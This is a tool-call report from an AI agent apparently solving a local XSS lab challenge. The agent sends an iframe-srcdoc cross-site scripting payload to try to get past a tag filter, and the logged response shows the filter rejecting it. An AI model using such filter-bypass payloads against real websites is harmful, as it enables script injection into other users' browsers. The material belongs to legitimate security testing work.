# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-4
- **Identifier**: test_iframe_srcdoc_bypass
- **Call ID**: 3KYQWOeBoNxSeI39Q0zLBAt8wOx

## Parameters

Parameter generation took **73.32s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32801/page",
    "query-params": "name=<iframe srcdoc=\"<script>alert('XSS')</script>\">",
    "method": "GET",
    "timeout": 10,
    "show-request": "yes",
    "keyword": "Sorry"
  },
  "identifier": "test_iframe_srcdoc_bypass",
  "call_expectations": "~5s, success when response does NOT contain 'Sorry, you can't use that tag' - meaning iframe passes the filter; if TypeError persists it confirms framework issue but at least proves iframe is allowed"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: Sorry
method: GET
query-params: name=<iframe srcdoc="<script>alert('XSS')</script>">
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32801/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32801/page)
[info] request packet (255 bytes):
GET /page?name=%3Ciframe+srcdoc%3D%22%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E%22%3E HTTP/1.1
Host: 127.0.0.1:32801
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32801 is open
[info] dns: 209ns, connect: 198.373µs, server: 3.299095ms, total: 4.255393ms
[info] response: HTTP/1.0 200 OK (body size: 816)
[info] request packet [size:255] saved to /home/djx/yakit-projects/temp/http-request-521036560.txt
[info] response packet [size:971] saved to /home/djx/yakit-projects/temp/http-response-3071053669.txt
[info] response packet (971 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 15:22:10 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: Sorry
[info] keyword match:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class='solution-text'>Sorry, you can't use that tag </div>
                                                       ^~~~~~                             
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>

``````````

## STDERR

(empty)
